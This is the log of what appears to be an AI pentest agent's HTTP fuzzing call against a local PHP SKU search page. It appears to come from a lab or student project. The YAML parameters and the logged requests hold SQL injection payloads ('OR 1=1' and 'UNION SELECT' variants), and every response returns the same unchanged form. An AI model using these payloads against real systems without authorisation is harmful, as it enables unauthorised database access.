# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MuDCREpgRQcgYX7VNoAZ4gWAQI
- **Identifier**: search_sqli_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form:
    search: '{{params(payload)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 4
method: GET
query: {}
redirect-times: 3
runtime_id: 196f5766-f044-40f7-8334-fdb09f36f98a
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
variables:
    payload:
        - test
        - ''' OR 1=1-- -'
        - ''' UNION SELECT NULL-- -'
        - x' UNION SELECT 1,2,3,4,5,6-- -
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 31,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 11\r\n\r\nsearch=test",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 263,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-366424743.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    },
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 41,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 23\r\n\r\nsearch=%27+OR+1%3D1--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 275,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2661838028.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    },
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 41,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 32\r\n\r\nsearch=%27+UNION+SELECT+NULL--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 284,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1522512662.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    },
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 50\r\n\r\nsearch=x%27+UNION+SELECT+1%2C2%2C3%2C4%2C5%2C6--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 302,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2081095207.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:03:53 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2470858311.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=4 ===
[info] [1/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=31ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=41ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=41ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2470858311.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 31ms
request #1 packet (preview):
GET /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

search=test
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-366424743.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:03:53 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #2 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 41ms
request #2 packet (preview):
GET /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 23

search=%27+OR+1%3D1--+-
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2661838028.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:03:53 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #3 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 41ms
request #3 packet (preview):
GET /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 32

search=%27+UNION+SELECT+NULL--+-
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1522512662.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:03:53 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #4 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 52ms
request #4 packet (preview):
GET /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 50

search=x%27+UNION+SELECT+1%2C2%2C3%2C4%2C5%2C6--+-
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2081095207.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:03:53 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /sku_search.php | 200 | 340 | 31ms | 
2 | /sku_search.php | 200 | 340 | 41ms | 
3 | /sku_search.php | 200 | 340 | 41ms | 
4 | /sku_search.php | 200 | 340 | 52ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/4_do_http_request_search_sqli_probe/manifest.json)
